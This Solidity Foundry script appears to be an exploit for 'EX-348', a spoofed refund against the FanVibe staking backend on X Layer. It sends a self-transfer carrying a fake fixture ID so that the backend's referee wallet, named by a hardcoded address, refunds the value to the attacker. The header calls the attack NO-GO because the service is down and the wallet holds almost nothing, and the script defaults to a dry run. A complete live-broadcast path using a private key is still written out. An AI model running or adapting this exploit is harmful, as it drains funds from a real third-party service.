// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// Minimal cheatcode interface (no forge-std dependency vendored).
interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function prank(address sender) external;
    function deal(address who, uint256 newBalance) external;
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function addr(uint256 privateKey) external view returns (address);
}

/// EX-348 — FanVibe unauthenticated /stake/report refund spoof (X Layer, chain 196).
///
/// VERDICT: NO-GO. The bug is a real off-chain backend defect (POST /stake/report ->
/// reportStakeTx never checks tx.to or receipt status; unknown fixture goes to
/// refundRejectedStake which sends tx.value native OKB from the backend referee wallet
/// to tx.from). The production Railway backend returns HTTP 404 "Application not found"
/// and the referee EOA 0x789e... holds only 0.000646976577595878 OKB (~$0.056), below the
/// $5 threshold and below any realistic bridge/CEX funding cost. Even if a refund succeeded,
/// it is asynchronous (backend sends a separate transaction), so no atomic flashloan exists.
/// This script exists only as the complete guarded artifact; default DRY_RUN=1 simulates
/// the self-transfer on a local fork and never broadcasts.
///
/// Env: RPC_URL (via forge --rpc-url), DRY_RUN (default 1), ATTACKER_ADDRESS,
///      ATTACK_VALUE_WEI (default 600000000000000 = 0.0006 OKB),
///      PRIVATE_KEY (broadcast only; never set for dry-run).
contract EX348SelfTransfer {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant REFEREE_FALLBACK = 0x789E6FCb4f3061b918991f670b9906c9c8E0723a;

    event PlannedSelfTransfer(
        address indexed attacker,
        address indexed to,
        uint256 valueWei,
        bytes32 fixtureId,
        uint8 outcome,
        bytes data
    );

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        uint256 value = vm.envOr("ATTACK_VALUE_WEI", uint256(600000000000000));
        address attacker = vm.envOr("ATTACKER_ADDRESS", address(0));
        if (attacker == address(0) && pk != 0) attacker = vm.addr(pk);

        require(attacker != address(0), "ATTACKER_ADDRESS or PRIVATE_KEY required");
        require(value > 0, "ATTACK_VALUE_WEI must be > 0");

        bytes32 fixtureId = bytes32("not-a-real-fixture");
        uint8 outcome = 0;
        bytes memory data = abi.encode(fixtureId, outcome);

        emit PlannedSelfTransfer(attacker, attacker, value, fixtureId, outcome, data);
        emit RefereeSnapshot(REFEREE_FALLBACK, REFEREE_FALLBACK.balance);

        if (dryRun) {
            require(pk == 0, "DRY_RUN=1: do not supply PRIVATE_KEY for dry run");
            // Fork simulation only: fund the attacker locally and execute the self-transfer.
            vm.deal(attacker, value + 0.001 ether);
            uint256 beforeBal = attacker.balance;
            vm.prank(attacker);
            (bool ok, ) = attacker.call{value: value}(data);
            require(ok, "self-transfer simulation failed");
            require(attacker.balance == beforeBal, "self-transfer must keep principal");
        } else {
            require(pk != 0, "PRIVATE_KEY required for broadcast");
            require(attacker == vm.addr(pk), "ATTACKER_ADDRESS must equal key address");
            vm.startBroadcast(pk);
            (bool ok, ) = attacker.call{value: value}(data);
            require(ok, "self-transfer failed");
            vm.stopBroadcast();
        }
    }

    event RefereeSnapshot(address indexed referee, uint256 balanceWei);
}
